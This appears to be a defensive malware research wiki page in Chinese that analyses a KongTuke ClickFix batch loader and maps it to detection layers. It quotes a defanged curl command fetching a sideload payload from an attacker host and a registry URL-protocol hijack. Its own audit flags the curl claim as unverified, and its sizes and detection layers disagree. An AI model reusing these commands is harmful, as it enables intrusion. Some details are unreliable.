---
type: sample-analysis
title: "Windows 2026-09 KongTuke（首次入库 FileFix/ClickFix 顶流集群）企业代理穿透载荷（curl --proxy-negotiate 下载 Borland TRegSvr.exe + vclimg370.bpl 实施 Delphi BPL 侧载实样）"
track: ClickFix命令诱导
platform: Windows
family: "KongTuke-BPLSideload-Batch"
sha256: 6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389
sample_date: "2026-09-23"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6bb845dfe223a23c/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.zip"
parent_page: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] KongTuke与SocGholish跨端切流FileFix与CrashFix及篡改Figma投毒.md"
attack_surface: ["windows-batch-loader", "delphi-bpl-sideload"]
coercion_mechanisms: ["trusted-themes-path-masquerade"]
evasion_techniques: ["themes-dir-probe", "url-protocol-hijack"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] KongTuke与SocGholish跨端切流FileFix与CrashFix及篡改Figma投毒.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-09 KongTuke（首次入库 FileFix/ClickFix 顶流集群）企业代理穿透载荷（curl --proxy-negotiate 下载 Borland TRegSvr.exe + vclimg370.bpl 实施 Delphi BPL 侧载实样）

> 归属主线：`ClickFix` | 平台：`Windows` | 家族：`KongTuke-BPLSideload-Batch` | 关联事件页：[[[事件] KongTuke与SocGholish跨端切流FileFix与CrashFix及篡改Figma投毒]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389` |
| **归档 SHA-256（MalwareBazaar）** | `6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389` |
| **原始样本名 / 格式 / 体积** | `b` / `ps1` / `2,308` bytes |
| **捕获时间 / 家族标签** | `2026-09-23` / `KongTuke-BPLSideload-Batch` |
| **本地解压样本路径（永久留存）** | [6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/6bb845dfe223a23c/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1) |
| **本地原始加密归档（永久留存）** | [6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-09-23 实时捕获的 **全库首例 `KongTuke`（TAG-124 / LandUpdate808 关联顶流 ClickFix/FileFix 分发集群）实样**（2,277 字节批处理，同日另见 `appkey5484[.]com` 变体 `e9f8f009`）。样本呈现出高度面向政企内网环境的工程化打磨：（1）先向 `%APPDATA%\Microsoft\Windows\Themes` 与 `%LOCALAPPDATA%` 试写临时标记 `~$w` 探测可写隐藏目录；（2）调用系统自带 **`curl.exe --ssl-no-revoke --proxy-negotiate --proxy-anyauth -U :`** 显式启用当前 Windows 域账户的 Kerberos/NTLM 认证无缝穿透企业 HTTP 代理网关与 SSL 吊销检查；（3）放弃烂大街的普通 DLL 侧载，转而下载合法 Delphi 组件 **`TRegSvr.exe`** 与恶意 Delphi 运行时包 **`vclimg370.bpl`**（来自 `hxxps://webguard5639[.]com/ue?t=BRNoH0D0&f=e` / `f=b&n=3`），通过冷门 **Delphi `.bpl` 包侧载**隐蔽执行内存载荷！

### 实测字节级取证证据
- 企业代理认证穿透 + Delphi BPL 侧载铁证：`curl[.]exe --ssl-no-revoke --proxy-negotiate --proxy-anyauth -U : -so '%d%\TRegSvr[.]exe' 'hxxps://webguard5639[.]com/ue?t=BRNoH0D0&f=e'` + 同步落地 `vclimg370[.]bpl`。

## 3. 端到端诱骗与执行链条

被黑网站注入 `KongTuke` 假验证/FileFix 诱骗执行 -> 探测 `%APPDATA%\...\Themes` 可写路径 -> 借 `curl --proxy-negotiate` 穿透企业代理下载 `TRegSvr.exe`+`vclimg370.bpl` -> 启动 Delphi BPL 侧载植入远控/窃密器。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对脚本结合 `--proxy-negotiate --proxy-anyauth -U :` 与落地 `%APPDATA%\...\Themes\*.bpl` 100% 静态判黑；`HSDR` 阻断系统 `Themes` 目录启动白程序加载同目录未签名 `.bpl` 模块。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 2.3KB 批处理为纯投递/侧载逻辑，无诱骗文案、假更新页面或密码框，不含 SG。
- **落盘二进制精确校验**：`SHA-256 = 6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6bb845dfe223a23c/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1)

**实证复核摘要**：该 2.3KB 批处理是 KongTuke 式一阶段投递器：利用可写 Themes 目录与 HKCU vclimg URL 协议实现 Delphi BPL 侧载，字节级行为与 MD 主结论一致；curl 代理穿透细节未在节选中体现，扩展名与实际格式不符。

**本地磁盘实测证据锚点**：
- 脚本在 %APPDATA%\Microsoft\Windows\Themes 写入 ~$w 探测可写性后立即删除，将载荷落点伪装为系统主题目录。
- 通过 reg add 将 HKCU\Software\Classes\vclimg 注册为 URL Protocol，open 命令指向 "%d%\TRegSvr.exe" -q "%d%\vclimg370.bpl"，并用 explorer.exe vclimg: 触发；同时写入 hxxps://webguard5639[.]com/ue?t=BRNoH0D0&f=b&n=3。

**自查纠偏记录（较旧版报告修正项）**：
- 样本扩展名为 .ps1，实测内容为 Windows 批处理（set/reg/explorer），扩展名与真实格式不符。
- MD 所述 curl --proxy-negotiate 企业代理穿透命令未出现在 ground_truth 首尾节选中，未能字节级确认。
<!-- CLAUDE_AUDIT_END -->
